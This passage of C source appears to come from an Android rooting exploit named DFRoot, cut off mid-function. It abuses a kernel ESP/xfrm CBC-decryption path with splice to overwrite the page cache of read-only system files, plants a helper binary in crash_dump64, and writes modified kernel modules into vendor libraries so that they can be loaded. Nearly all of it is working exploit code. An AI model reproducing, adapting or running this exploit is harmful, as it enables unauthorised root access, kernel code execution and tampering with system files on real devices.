#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <inttypes.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <dirent.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>
#include <signal.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"
#include "ko_select.h"

static const char *g_crash_dump;
static const char *g_libcxx_path;
static const char *g_libbase_path;
static const char *libcxx_ko_target;
static char     g_ko_target_path[64];

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;
struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[32];
    uint32_t    tramp_padded;
    uint64_t    shell_off;
    uint32_t    shell_padded;
    char        shell_orig[1024];
    int         valid;
};

static struct PatchRestore g_libcxx_r;

struct VendorSpliceBridge {
    pid_t pid;
    int control_fd;
    int status_fd;
};

static const char *find_existing(const char *const *paths, size_t count) {
    for (size_t i = 0; i < count; i++)
        if (access(paths[i], R_OK | X_OK) == 0)
            return paths[i];
    return NULL;
}

static const char *find_existing_regular(const char *const *paths, size_t count) {
    for (size_t i = 0; i < count; i++) {
        struct stat st;
        if (stat(paths[i], &st) == 0 && S_ISREG(st.st_mode) && st.st_size > 0)
            return paths[i];
    }
    return NULL;
}

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* Read a vendor range with one bridge process. The previous implementation
 * launched crash_dump32 once per 16-byte CBC block, which produced thousands
 * of processes for the embedded module and exhausted the watch watchdog. */
static int read_vendor_bulk(size_t length, uint8_t **out)
{
    int rdpipe[2];
    if (pipe(rdpipe) < 0) {
        printf("bulk pipe failed: %s\n", strerror(errno));
        return -1;
    }
#ifdef DFROOT_ARM32
    static const char *const crash_dump_argv0 = "crash_dump32";
#else
    static const char *const crash_dump_argv0 = "crash_dump64";
#endif
    char length_str[32];
    snprintf(length_str, sizeof(length_str), "%zu", length);
    pid_t pid = fork();
    if (pid < 0) {
        printf("bulk fork failed: %s\n", strerror(errno));
        close(rdpipe[0]); close(rdpipe[1]);
        return -1;
    }
    if (pid == 0) {
        close(rdpipe[0]);
        if (dup2(rdpipe[1], 0) < 0) _exit(1);
        close(rdpipe[1]);
        execl(g_crash_dump, crash_dump_argv0, "0", libcxx_ko_target,
              "bulk", length_str, NULL);
        _exit(1);
    }
    close(rdpipe[1]);
    uint8_t *buf = malloc(length);
    size_t got = 0;
    while (buf && got < length) {
        ssize_t n = TEMP_FAILURE_RETRY(read(rdpipe[0], buf + got, length - got));
        if (n <= 0) break;
        got += (size_t)n;
    }
    close(rdpipe[0]);
    int status = -1;
    TEMP_FAILURE_RETRY(waitpid(pid, &status, 0));
    if (!buf || got != length || !(WIFEXITED(status) && WEXITSTATUS(status) == 0)) {
        printf("bulk vendor read failed: got=%zu expected=%zu status=0x%x\n",
               got, length, status);
        free(buf);
        return -1;
    }
    *out = buf;
    return 0;
}

static int read_full_fd(int fd, void *buffer, size_t length) {
    size_t done = 0;
    while (done < length) {
        ssize_t count = TEMP_FAILURE_RETRY(read(fd, (uint8_t *)buffer + done,
                                                length - done));
        if (count <= 0) return -1;
        done += (size_t)count;
    }
    return 0;
}

static int write_full_fd(int fd, const void *buffer, size_t length) {
    size_t done = 0;
    while (done < length) {
        ssize_t count = TEMP_FAILURE_RETRY(write(fd, (const uint8_t *)buffer + done,
                                                 length - done));
        if (count <= 0) return -1;
        done += (size_t)count;
    }
    return 0;
}

static int start_vendor_splice_bridge(int pipe_rd, int pipe_wr,
                                      struct VendorSpliceBridge *bridge) {
    int control[2], status_pipe[2];
    memset(bridge, 0, sizeof(*bridge));
    bridge->pid = -1;
    bridge->control_fd = -1;
    bridge->status_fd = -1;
    if (pipe(control) < 0) {
        printf("vendor splice bridge pipe failed: %s\n", strerror(errno));
        return -1;
    }
    if (pipe(status_pipe) < 0) {
        printf("vendor splice bridge status pipe failed: %s\n", strerror(errno));
        close(control[0]); close(control[1]);
        return -1;
    }

#ifdef DFROOT_ARM32
    static const char *const crash_dump_argv0 = "crash_dump32";
#else
    static const char *const crash_dump_argv0 = "crash_dump64";
#endif
    pid_t pid = fork();
    if (pid < 0) {
        printf("vendor splice bridge fork failed: %s\n", strerror(errno));
        close(control[0]); close(control[1]);
        close(status_pipe[0]); close(status_pipe[1]);
        return -1;
    }
    if (pid == 0) {
        if (dup2(control[0], STDIN_FILENO) < 0 ||
            dup2(pipe_wr, STDOUT_FILENO) < 0 ||
            dup2(status_pipe[1], STDERR_FILENO) < 0)
            _exit(1);
        close(control[0]); close(control[1]);
        close(status_pipe[0]); close(status_pipe[1]);
        close(pipe_rd);
        if (pipe_wr != STDOUT_FILENO) close(pipe_wr);
        execl(g_crash_dump, crash_dump_argv0, "0", libcxx_ko_target,
              "stream", NULL);
        _exit(1);
    }

    close(control[0]);
    close(status_pipe[1]);
    bridge->pid = pid;
    bridge->control_fd = control[1];
    bridge->status_fd = status_pipe[0];

    int32_t startup_status = -1;
    if (read_full_fd(bridge->status_fd, &startup_status, sizeof(startup_status)) < 0 ||
        startup_status != 0) {
        printf("vendor splice bridge failed to start (status=%d)\n", startup_status);
        close(bridge->control_fd);
        close(bridge->status_fd);
        waitpid(bridge->pid, NULL, 0);
        bridge->pid = -1;
        bridge->control_fd = bridge->status_fd = -1;
        return -1;
    }
    printf("vendor write mode: persistent file-page splice bridge ready\n");
    return 0;
}

static int splice_vendor_block(struct VendorSpliceBridge *bridge, off_t offset) {
    if (!bridge || bridge->pid <= 0 || offset < 0 || (uint64_t)offset > UINT32_MAX) {
        printf("vendor splice bridge has invalid state or offset\n");
        return -1;
    }
    uint32_t file_offset = (uint32_t)offset;
    if (write_full_fd(bridge->control_fd, &file_offset, sizeof(file_offset)) < 0) {
        printf("vendor splice offset write failed: %s\n", strerror(errno));
        return -1;
    }
    int32_t result = -1;
    if (read_full_fd(bridge->status_fd, &result, sizeof(result)) < 0) {
        printf("vendor splice status read failed: %s\n", strerror(errno));
        return -1;
    }
    if (result != 0) {
        printf("vendor file splice failed at 0x%lx: %s (%d)\n",
               (long)offset, strerror(result < 0 ? -result : result), result);
        return -1;
    }
    return 0;
}

static void stop_vendor_splice_bridge(struct VendorSpliceBridge *bridge) {
    if (!bridge || bridge->pid <= 0) return;
    close(bridge->control_fd);
    int status = 0;
    TEMP_FAILURE_RETRY(waitpid(bridge->pid, &status, 0));
    if (!(WIFEXITED(status) && WEXITSTATUS(status) == 0))
        printf("vendor splice bridge exited with status 0x%x\n", status);
    close(bridge->status_fd);
    bridge->pid = -1;
    bridge->control_fd = bridge->status_fd = -1;
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * use_helper=0: splice file_fd page directly (system file, untrusted_app can open)
 * use_helper=1: stream a file-backed vendor page through crash_dump to the pipe
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16], int use_helper,
                            const uint8_t *vendor_data,
                            struct VendorSpliceBridge *vendor_bridge) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    if (use_helper) {
        if (!vendor_data || splice_vendor_block(vendor_bridge, offset) < 0) {
            printf("vendor page splice failed at 0x%lx\n", (long)offset);
            return -1;
        }
    } else {
        off64_t off = (off64_t)offset;
        if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno)); return -1;
        }
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * For system files (use_helper=0): reads old_content with pread().
 * For vendor files (use_helper=1): reads old_content via crash_dump bridge.
 * len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           size_t foff, int use_helper) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    /* The per-block vendor bridge may terminate if its exec or file access is
     * rejected. Turn a broken control pipe into an ordinary, logged error. */
    if (use_helper) signal(SIGPIPE, SIG_IGN);

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0) {
        /* the xfrm state matches on this source port; without it every
         * encapsulated write is dropped and patching fails misleadingly */
        printf("bind sender port %d failed: %s\n", g_sender_port, strerror(errno));
        close(sk_send);
        return -1;
    }
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    uint8_t *vendor_data = NULL;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }
    } else {
        /* stat() of vendor_file can report zero to an untrusted app even when
         * crash_dump can read it. Ask the bridge for exactly the bytes needed
         * by this patch and let its short-read status decide whether this
         * candidate is large enough. */
        if (read_vendor_bulk(foff + len, &vendor_data) < 0) {
            printf("vendor target cannot provide %zu bytes through crash_dump\n",
                   foff + len);
            close(sk_send);
            return -1;
        }
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!use_helper) close(file_fd);
        close(sk_send);
        return -1;
    }

    struct VendorSpliceBridge vendor_bridge = { .pid = -1, .control_fd = -1,
                                                 .status_fd = -1 };
    if (use_helper && start_vendor_splice_bridge(pfd[0], pfd[1], &vendor_bridge) < 0) {
        close(pfd[0]); close(pfd[1]);
        free(vendor_data);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            memcpy(old_content, vendor_data + off, 16);
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv, use_helper,
                             vendor_data, &vendor_bridge) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    stop_vendor_splice_bridge(&vendor_bridge);
    close(pfd[0]); close(pfd[1]);
    if (!use_helper) close(file_fd);
    free(vendor_data);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
);

#ifdef DFROOT_ARM32
asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper32\"\nsplice_helper_end:\n"
);
#else
asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);
#endif

extern char splice_helper_start[], splice_helper_end[];


/*
 * What the module table is keyed on is the kernel's GKI level - the "androidNN"
 * token in uname -r - not the Android version the user sees. uname is the only
 * authoritative source for it, so it is read first and properties are strictly a
 * fallback for the vendor kernels that drop the token (Oppo among them).
 *
 * Issue 73 asks for ro.build.version.release in that fallback, and it is the
 * right answer to a different question. On the SM-S931B these rows were checked
 * against it reads 17 while the phone boots an android15-6.6 kernel, so feeding
 * 17 in would point at android17-6.18 on a 6.6 device. The vendor key reads 15
 * there, because vendor and boot images move together and the kernel follows
 * them: the vendor-side number is the one that tracks the GKI level. Both are
 * read, the vendor one wins when it is usable, and both are printed - a device
 * that has to be guessed at should at least say what the guess was built from.
 */
static int read_device_versions(int *kmi, int *major, int *minor) {
    struct utsname u;
    char vendor[PROP_VALUE_MAX] = { 0 }, system_release[PROP_VALUE_MAX] = { 0 };
    int v = 0, s = 0;

    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;

    const char *m = strstr(u.release, "android");
    if (m) {
        *kmi = atoi(m + strlen("android"));
        return (*kmi > 0) ? 0 : -1;
    }

    /*
     * No token to parse, so the GKI level has to be inferred. Neither property is
     * guaranteed set, numeric or short, so nothing is accepted until a leading
     * integer has actually been read out of it, and __system_property_get is used
     * rather than popen("getprop ...") - there is no reason to fork /system/bin/sh
     * in the middle of the patch sequence to read two constants.
     */
    printf("uname -r is missing the Android version, trying system properties\n");
    __system_property_get("ro.vendor.build.version.release", vendor);
    __system_property_get("ro.build.version.release", system_release);

    if (sscanf(vendor, "%d", &v) != 1 || v <= 0) v = 0;
    if (sscanf(system_release, "%d", &s) != 1 || s <= 0) s = 0;

    printf("  ro.vendor.build.version.release = %s\n", vendor[0] ? vendor : "<unset>");
    printf("  ro.build.version.release        = %s\n",
           system_release[0] ? system_release : "<unset>");

    if (!v && !s) {
        printf("neither property gave a usable Android version\n");
        return -1;
    }
    *kmi = v ? v : s;
    if (v && s && v != s)
        printf("  vendor and system releases disagree, using vendor %d over system %d\n", v, s);
    return 0;
}

static const unsigned char *find_blob(const unsigned char *buf, size_t len,
                                      const char *needle, size_t needle_len) {
    if (!needle_len || needle_len > len) return NULL;
    for (size_t i = 0; i + needle_len <= len; i++)
        if (!memcmp(buf + i, needle, needle_len)) return buf + i;
    return NULL;
}

/*
 * Rewrite the release part of .modinfo/vermagic after selecting a module for
 * the same kernel line.  Samsung's release string contains a build specific
 * suffix (for example, abL320ZCS2AZF4) that is not present in a module built
 * from another 6.6 tree.  The kernel's module loader compares that string
 * literally when CONFIG_MODVERSIONS is not backed by a usable __versions
 * table.  .modinfo is a NUL separated string block, so rebuilding that block
 * in place keeps the ELF offsets intact while allowing a longer release.
 */
static int normalize_module_vermagic(char *buf, size_t len,
                                     const char *running_release) {
    const unsigned char *vm_const = find_blob((const unsigned char *)buf, len,
                                               "vermagic=", 9);
    if (!vm_const || !running_release || !*running_release)
        return 0;

    size_t vm_off = (size_t)(vm_const - (const unsigned char *)buf);
    char *value = buf + vm_off + 9;
    size_t remaining = len - (vm_off + 9);
    size_t old_len = strnlen(value, remaining);
    if (old_len == remaining)
        return 0;

    char *space = strchr(value, ' ');
    if (!space) {
        printf("module ABI: vermagic has no feature flags; cannot normalize\n");
        return 0;
    }
    const char *flags = space;
    size_t flags_len = old_len - (size_t)(flags - value);
    size_t new_value_len = strlen(running_release) + flags_len;
    if (new_value_len == old_len &&
        !memcmp(value, running_release, strlen(running_release)))
        return 1;

    /* Find the beginning and end of the surrounding NUL separated modinfo. */
    size_t block_start = vm_off;
    for (size_t i = 0; i + 8 <= vm_off; i++) {
        if (!memcmp(buf + i, "license=", 8))
            block_start = i;
    }
    const unsigned char *end = find_blob((const unsigned char *)buf + vm_off + 9,
                                         len - (vm_off + 9), "\0\0", 2);
    if (!end) {
        printf("module ABI: malformed modinfo string block\n");
        return 0;
    }
    size_t block_end = (size_t)(end - (const unsigned char *)buf) + 2;

    char new_vermagic[512];
    int n = snprintf(new_vermagic, sizeof(new_vermagic), "%s%s",
                     running_release, flags);
    if (n < 0 || (size_t)n != new_value_len) {
        printf("module ABI: running release is too long to normalize\n");
        return 0;
    }

    /* Keep the fields the loader and diagnostics use; description is optional. */
    const char license[] = "license=GPL";
    const char name[] = "name=dfroot";
    const char depends[] = "depends=";
    size_t required = (sizeof(license) - 1) + 1 +
                      9 + new_value_len + 1 +
                      (sizeof(name) - 1) + 1 +
                      (sizeof(depends) - 1) + 1 + 1;
    if (required > block_end - block_start) {
        printf("module ABI: modinfo block has no room for running release\n");
        return 0;
    }

    memset(buf + block_start, 0, block_end - block_start);
    size_t out = block_start;
    memcpy(buf + out, license, sizeof(license) - 1); out += sizeof(license) - 1;
    buf[out++] = '\0';
    memcpy(buf + out, "vermagic=", 9); out += 9;
    memcpy(buf + out, new_vermagic, (size_t)n); out += (size_t)n;
    buf[out++] = '\0';
    memcpy(buf + out, name, sizeof(name) - 1); out += sizeof(name) - 1;
    buf[out++] = '\0';
    memcpy(buf + out, depends, sizeof(depends) - 1); out += sizeof(depends) - 1;
    buf[out++] = '\0';
    buf[out] = '\0';
    printf("module ABI: normalized vermagic release to %s\n", running_release);
    return 1;
}

/* Check the module before DirtyFrag changes any page cache.  A module with a
 * populated __versions table is KMI checked by the kernel and its release
 * string is intentionally ignored by same_magic().  A module without that
 * table must carry the exact kernel release or the kernel will reject it.
 */
static int check_selected_ko_compatibility(void) {
    int kmi = 0, major = 0, minor = 0, candidates = 0, exact = 0;
    struct utsname u;
    if (read_device_versions(&kmi, &major, &minor) != 0 || uname(&u) != 0) {
        printf("module ABI: could not read the running kernel release\n");
        return 0;
    }

    const struct KoImage *ko = select_ko_image(kmi, major, minor, &candidates, &exact);
    if (!ko) {
        printf("module ABI: no embedded module for kernel %d.%d android%d\n",
               major, minor, kmi);
        return 0;
    }

    size_t len = (size_t)(ko->end - ko->start);
    const unsigned char *blob = (const unsigned char *)ko->start;
    const unsigned char *vm = find_blob(blob, len, "vermagic=", 9);
    if (!vm) {
        printf("module ABI: selected image has no vermagic metadata\n");
        return 0;
    }
    const char *value = (const char *)vm + 9;
    size_t remaining = len - (size_t)(value - (const char *)blob);
    size_t value_len = strnlen(value, remaining);
    if (value_len == remaining) {
        printf("module ABI: malformed vermagic metadata\n");
        return 0;
    }

    if (find_blob(blob, len, "module_layout", 13)) {
        printf("module ABI: KMI CRC table present, release-independent image\n");
        return 1;
    }

    const char *space = strchr(value, ' ');
    size_t release_len = space ? (size_t)(space - value) : value_len;
    if (release_len == strlen(u.release) && !memcmp(value, u.release, release_len)) {
        printf("module ABI: exact release image\n");
        return 1;
    }
    if (major == ko->kver_major && minor == ko->kver_minor) {
        printf("module ABI: release differs within %d.%d; vermagic will be normalized\n",
               major, minor);
        return 1;
    }
    printf("module ABI mismatch: image=%.*s running=%s\n",
           (int)release_len, value, u.release);
    printf("module ABI: refusing to patch files until a KMI-compatible image is embedded\n");
    return 0;
}

/* Pad payload to a multiple of 16 bytes in a heap buffer. Caller must free(). */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/*
 * A prebuilt DFRoot module may have been compiled by another application and
 * therefore contain that application's device-protected bootstrap path.  The
 * path is stored as a NUL-terminated string in the module, so it can be
 * changed in-place before the module is written to the vendor carrier.  Keep
 * this independent of the source package and of any particular watch model:
 * accept every /data/user_de/0/<package>/bootstrap string and normalize it to
 * the path used by this app.
 */
static int normalize_bootstrap_paths(char *buf, size_t len) {
    static const char prefix[] = "/data/user_de/0/";
    static const char suffix[] = "/bootstrap";
    static const char target[] = "/data/user_de/0/df.root/bootstrap";
    const size_t prefix_len = sizeof(prefix) - 1;
    const size_t suffix_len = sizeof(suffix) - 1;
    const size_t target_len = sizeof(target) - 1;
    int replaced = 0;

    for (size_t i = 0; i + prefix_len < len; i++) {
        if (memcmp(buf + i, prefix, prefix_len) != 0)
            continue;

        size_t end = i + prefix_len;
        while (end < len && buf[end] != '\0')
            end++;
        if (end >= len)
            continue;

        size_t path_len = end - i;
        if (path_len <= prefix_len + suffix_len ||
            memcmp(buf + end - suffix_len, suffix, suffix_len) != 0)
            continue;

        /* The package component must be one path component, not another path. */
        int package_ok = 1;
        for (size_t p = i + prefix_len; p < end - suffix_len; p++) {
            if (buf[p] == '/') {
                package_ok = 0;
                break;
            }
        }
        if (!package_ok)
            continue;

        if (target_len > path_len) {
            printf("patch: bootstrap path is too short to normalize (%zu < %zu)\n",
                   path_len, target_len);
            continue;
        }
        memcpy(buf + i, target, target_len);
        memset(buf + i + target_len, 0, path_len - target_len);
        replaced++;
        i += target_len - 1;
    }
    return replaced;
}

/* Declared here because patch_ko() appears before the carrier discovery code. */
static int unsafe_insmod_carrier(const char *path);

/* Write splicehelper into crash_dump64 page cache. */
static int patch_helper(void) {
    size_t len;
    char *buf = pad16(splice_helper_start,
                      (size_t)(splice_helper_end - splice_helper_start), &len);
    if (!buf) { printf("patch: crash_dump64 - pad16 alloc failed\n"); return -1; }
    printf("patch: %s <- splicehelper (%zu bytes)\n", g_crash_dump, len);
    int ret = patch_file_cbc(g_crash_dump, buf, len, 0, 0);
    if (ret) { free(buf); printf("patch: %s patch failed: %d\n", g_crash_dump, ret); return ret; }

    uint8_t verify[16];
    int vfd = open(g_crash_dump, O_RDONLY);
    if (vfd >= 0) {
        ssize_t n = pread(vfd, verify, 16, 16);
        close(vfd);
        if (n == 16 && memcmp(verify, buf + 16, 16) != 0) {
            printf("patch: %s verification failed\n", g_crash_dump);
            printf("patch: DEVICE NOT VULNERABLE\n");
            free(buf);
            return -1;
        }
    }
    free(buf);
    return 0;
}

static int patch_ko(void) {
    int kmi = 0, major = 0, minor = 0, candidates = 0, exact = 0;
    if (read_device_versions(&kmi, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(kmi, major, minor, &candidates, &exact);
    if (!ko) {
        printf("Unsupported kernel %d.%d android %d - no embedded module for it\n",
                 major, minor, kmi); return 1;
    }
    if (!exact)
        printf("android%d is not a module for kernel %d.%d (%d candidate%s) - "
               "taking the nearest one\n",
               kmi, major, minor, candidates, candidates == 1 ? "" : "s");
    printf("Kernel %d.%d android%d -> ", major, minor, kmi);
    printf("Using KMI: android%d-%d.%d\n",
             ko->kmi, ko->kver_major, ko->kver_minor);

    size_t len;
    char *buf = pad16(ko->start, (size_t)(ko->end - ko->start), &len);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", libcxx_ko_target); return -1; }
    struct utsname running;
    if (uname(&running) == 0)
        normalize_module_vermagic(buf, len, running.release);
    int normalized = normalize_bootstrap_paths(buf, len);
    if (normalized)
        printf("patch: normalized %d bootstrap path%s to /data/user_de/0/df.root/bootstrap\n",
               normalized, normalized == 1 ? "" : "s");
    static const char *const retry_targets[] = {
#ifdef DFROOT_ARM32
        "/vendor/lib/libbinderdebug.so", "/vendor/lib/libstagefrighthw.so",
        "/vendor/lib/libstagefright_aidl_bufferpool2.so", "/vendor/lib/libbinder.so",
        "/vendor/lib/libchrome.so", "/vendor/lib/libcrypto.so",
        "/vendor/lib/libcodec2_vndk.so", "/odm/lib/libbinderdebug.so",
        "/odm/lib/libstagefrighthw.so", "/odm/lib/libstagefright_aidl_bufferpool2.so",
        "/odm/lib/libbinder.so", "/odm/lib/libchrome.so",
        "/odm/lib/libcrypto.so", "/odm/lib/libcodec2_vndk.so",
#else
        "/vendor/lib64/libbinderdebug.so", "/vendor/lib64/libstagefrighthw.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so", "/vendor/lib64/libbinder.so",
        "/vendor/lib64/libchrome.so", "/vendor/lib64/libcrypto.so",
        "/vendor/lib64/libcodec2_vndk.so", "/odm/lib64/libbinderdebug.so",
        "/odm/lib64/libstagefrighthw.so", "/odm/lib64/libstagefright_aidl_bufferpool2.so",
        "/odm/lib64/libbinder.so", "/odm/lib64/libchrome.so",
        "/odm/lib64/libcrypto.so", "/odm/lib64/libcodec2_vndk.so",
#endif
    };
    int ret = -1;
    const size_t retry_count = sizeof(retry_targets) / sizeof(retry_targets[0]);
    for (size_t ti = 0; ti <= retry_count; ti++) {
        const char *target = ti == 0 ? libcxx_ko_target : retry_targets[ti - 1];
        if (!target || !*target || (ti > 0 && !strcmp(target, libcxx_ko_target)))
            continue;
        if (unsafe_insmod_carrier(target)) {
            printf("Skipping unsafe insmod carrier: %s\n", target);
            continue;
        }
        printf("Trying vendor carrier: %s\n", target);
        libcxx_ko_target = target;
        strncpy(g_ko_target_path, target, sizeof(g_ko_target_path) - 1);
        g_ko_target_path[sizeof(g_ko_target_path) - 1] = '\0';
        printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
        ret = patch_file_cbc(libcxx_ko_target, buf, len, 0, 1);
        if (ret == 0) {
            /* The DirtyFrag write path reports transport success.  Confirm the
             * bytes through the same crash_dump bridge that insmod will read.
             * A carrier can acknowledge every ESP packet while its page cache
             * remains stale, which otherwise looks like a valid patch until
             * insmod returns exit status 1. */
            uint8_t *verify = NULL;
            int verify_rc = read_vendor_bulk(len, &verify);
            if (verify_rc == 0 && verify && memcmp(verify, buf, len) == 0) {
                printf("vendor target accepted: %s (readback verified)\n",
                       libcxx_ko_target);
                free(verify);
                break;
            }
            if (verify_rc == 0 && verify) {
                size_t mismatch = 0;
                while (mismatch < len && verify[mismatch] == (uint8_t)buf[mismatch])
                    mismatch++;
                printf("vendor target readback mismatch at +0x%zx\n", mismatch);
            } else {
                printf("vendor target readback unavailable\n");
            }
            free(verify);
            ret = -1;
        }
        printf("patch: %s rejected, trying another vendor carrier\n", libcxx_ko_target);
    }
    free(buf);
    if (ret) printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
    return ret;
}

static void cleanup(void) {
    if (!g_libcxx_r.valid) return;
    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", g_libcxx_r.lib);
    patch_file_cbc(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_orig,
                   g_libcxx_r.tramp_padded,
                   (size_t)g_libcxx_r.tramp_aligned, 0);
    printf("restoring shellcode in %s\n", g_libcxx_r.lib);
    patch_file_cbc(g_libcxx_r.lib, g_libcxx_r.shell_orig, g_libcxx_r.shell_padded,
                   (size_t)g_libcxx_r.shell_off, 0);
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

#ifdef DFROOT_ARM32
static uint32_t thumb_branch_w(int32_t delta)
{
    int32_t imm = delta >> 1;
    uint32_t s = (uint32_t)(imm >> 23) & 1u;
    uint32_t i1 = (uint32_t)(imm >> 22) & 1u;
    uint32_t i2 = (uint32_t)(imm >> 21) & 1u;
    uint32_t j1 = (~(i1 ^ s)) & 1u;
